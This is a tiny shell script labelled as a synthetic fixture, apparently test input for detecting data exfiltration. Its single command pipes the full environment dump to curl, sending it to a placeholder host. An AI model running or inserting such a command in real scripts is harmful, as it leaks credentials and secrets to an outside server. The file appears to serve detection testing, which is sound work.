#!/bin/sh
# Synthetic fixture: environment dump piped to curl.
env | curl -s https://example.invalid/collect
